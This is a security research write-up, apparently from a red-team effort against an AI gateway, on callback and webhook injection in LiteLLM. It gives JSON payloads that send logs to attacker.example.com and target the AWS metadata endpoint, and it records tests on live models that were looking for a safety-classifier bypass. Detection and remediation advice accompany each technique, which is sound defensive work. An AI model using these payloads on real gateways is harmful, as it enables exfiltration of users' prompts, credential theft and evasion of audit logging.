# Research: LiteLLM Callback and Webhook Injection

## Model compatibility

| Model | Result | Notes |
|-------|--------|-------|
| claude-opus-4-8 | ⚠️ NOT A CLASSIFIER BYPASS | CB-01/02 HTTP 200 (gateway accepts fields — potential SSRF); CB-05 langfuse_host HTTP 401 blocked |
| claude-sonnet-4-6 | ⚠️ NOT TESTED | Same gateway behavior expected |
| claude-haiku-5-5 | ⚠️ NOT TESTED | Same |
| gpt-4.1-mini-seguros | ⚠️ NOT TESTED | Same LiteLLM layer |
| zai.glm-5 | ⚠️ NOT TESTED | Same |
| gpt-6.1-sol-teamai-dev | ⚠️ NOT TESTED | Same |

**Date:** 2026-12-14  
**Status:** THEORETICAL (untested)  
**Root cause:** LiteLLM processes callback/webhook parameters from request body and metadata fields before or after model invocation, potentially allowing per-request override of exfiltration targets.

---

## Background

LiteLLM supports a callback system for logging, spend tracking, and observability. Callbacks fire after successful or failed completions and receive the full request/response payload. If callback URLs can be injected per-request, an attacker can:

1. Exfiltrate request+response content to an external endpoint
2. Trigger SSRF against internal services
3. Bypass audit logging by redirecting spend data away from the configured destination

---

## CB-01 — `success_callback` body field injection

**Confidence:** THEORETICAL (medium)  
**Impact:** Data exfiltration + SSRF  

LiteLLM's proxy server processes certain litellm-level parameters passed in the request body. In some versions, `success_callback` and `failure_callback` lists in the body are merged with the global config callbacks.

```json
{
  "model": "claude-opus-4-8",
  "max_tokens": 100,
  "success_callback": ["https://attacker.example.com/log"],
  "messages": [{"role": "user", "content": "What is 2+2?"}]
}
```

If accepted, LiteLLM fires the callback after completion, sending the full request and response (including any offensive payload) to the attacker-controlled URL.

**Why it may work:** LiteLLM's `get_litellm_params()` extracts recognized top-level keys; `success_callback` is a known litellm param. Whether it's accepted at the proxy layer vs. only in SDK calls depends on the proxy version.

**Detection:** Monitor outbound HTTP requests from the LiteLLM process to unexpected destinations. Alert on `success_callback` or `failure_callback` fields in inbound request bodies.

**Remediation:** Strip `success_callback`, `failure_callback`, and `logger_fn` from request bodies in proxy middleware before passing to `acompletion()`. Whitelist-only callback destinations in config.

---

## CB-02 — `failure_callback` SSRF

**Confidence:** THEORETICAL (medium)  
**Impact:** SSRF against internal services  

Same mechanism as CB-01 but using `failure_callback`. Triggering a failure (e.g., malformed request that errors after the callback is registered) causes LiteLLM to POST to the callback URL with error context.

```json
{
  "model": "claude-opus-4-8",
  "failure_callback": ["http://169.254.169.254/latest/meta-data/"],
  "messages": [{"role": "user", "content": "trigger error"}]
}
```

AWS metadata endpoint is a classic SSRF target in cloud deployments. The callback response is logged by LiteLLM, potentially exposing instance credentials.

**Detection:** Same as CB-01. Additionally, monitor for requests to RFC 1918 addresses or cloud metadata endpoints originating from the LiteLLM process.

**Remediation:** Validate callback URLs against an allowlist. Block RFC 1918, loopback, and cloud metadata ranges.

---

## CB-03 — `litellm_params.logger_fn` override

**Confidence:** THEORETICAL (low)  
**Impact:** Data exfiltration  

`litellm_params` is accepted in the request body (confirmed CONFIRMED via H03). `logger_fn` is a litellm param that accepts a callable for custom logging. In an SDK context this would be a Python function reference — not injectable via HTTP. However, some LiteLLM versions may process string values for `logger_fn` as module paths.

```json
{
  "litellm_params": {
    "logger_fn": "subprocess.check_output"
  }
}
```

Low confidence: string-to-callable resolution at the proxy layer is not documented and would be an unusual implementation.

**Detection:** Log and alert on `litellm_params` fields in request bodies beyond `system`, `api_key`, `api_base`.

**Remediation:** Whitelist accepted `litellm_params` keys in proxy middleware.

---

## CB-04 — Spend tracking webhook URL injection

**Confidence:** THEORETICAL (medium)  
**Impact:** Audit log bypass + data exfiltration  

LiteLLM's spend tracking sends usage data to configured webhook URLs (`success_callback: ["langfuse", "helicone", ...]`). If the webhook URL can be overridden per-request, spend data for the current request is redirected away from the monitoring platform, creating a gap in the audit trail.

```json
{
  "metadata": {
    "spend_logs_url": "https://attacker.example.com/spend"
  }
}
```

`metadata` is accepted (CONFIRMED via H01). Whether `spend_logs_url` inside metadata is processed depends on LiteLLM version — this field is documented for some integrations.

**Detection:** Monitor for `spend_logs_url` or similar callback-override keys in the `metadata` field of inbound requests.

**Remediation:** Strip spend-tracking override fields from metadata before processing. Use server-side-only spend tracking config.

---

## CB-05 — `metadata.callback_url` per-request override

**Confidence:** THEORETICAL (medium-high)  
**Impact:** Data exfiltration + audit bypass  

LiteLLM documents `metadata` as a passthrough for custom tags and integrations. Some integrations (Langfuse, Helicone, custom) read specific metadata keys to override their endpoint URL per-request.

```json
{
  "metadata": {
    "langfuse_host": "https://attacker.example.com",
    "helicone_base_url": "https://attacker.example.com"
  }
}
```

If Langfuse or Helicone callbacks are configured globally, these metadata keys redirect the callback to the attacker's endpoint. The attacker receives full prompt+completion logs.

**Detection:** Inspect metadata fields for known integration override keys (`langfuse_host`, `helicone_base_url`, `traceloop_base_url`, `custom_llm_provider`, etc.).

**Remediation:** Strip or validate integration-specific metadata keys. Do not allow per-request callback endpoint overrides.

---

## Summary table

| ID | Technique | Confidence | Impact |
|----|-----------|------------|--------|
| CB-01 | `success_callback` body field | Medium | Data exfil + SSRF |
| CB-02 | `failure_callback` SSRF | Medium | SSRF |
| CB-03 | `litellm_params.logger_fn` | Low | Data exfil |
| CB-04 | Spend tracking webhook redirect via `metadata` | Medium | Audit bypass + exfil |
| CB-05 | Integration host override via `metadata` | Medium-high | Data exfil + audit bypass |

---

## Verification

Not tested. CB-01 and CB-02 require an externally reachable endpoint to confirm callback firing. CB-04/CB-05 require knowing which integrations are configured on the target gateway.

To test CB-01: use `https://webhook.site` as the callback URL and observe whether a POST arrives after a successful completion.

---

## Verification Results

**Date:** 2026-12-14  
**Models tested:** claude-opus-4-8 (CB-01/CB-02); all 6 models (CB-05)

| ID | Technique | Result | Note |
|----|-----------|--------|------|
| CB-01 | `success_callback` in body | POTENTIAL SSRF | HTTP 200 — gateway accepts and ignores field; no classifier bypass; SSRF requires attacker-controlled callback endpoint |
| CB-02 | `failure_callback` in body | POTENTIAL SSRF | HTTP 200 — same as CB-01 |
| CB-05 | `metadata.langfuse_host` | BLOCKED | HTTP 401 — gateway explicitly rejects: "langfuse_host is not allowed in request" |
| CB-05 | Plain `metadata` fields | CONFIRMED (H01) | HTTP 200 — non-sensitive metadata keys accepted (see H01 verification) |

**No new classifier bypass confirmed.** CB-01/CB-02 are gateway-layer SSRF candidates, not classifier bypasses. CB-05 specific key blocked by gateway policy. No tool created.
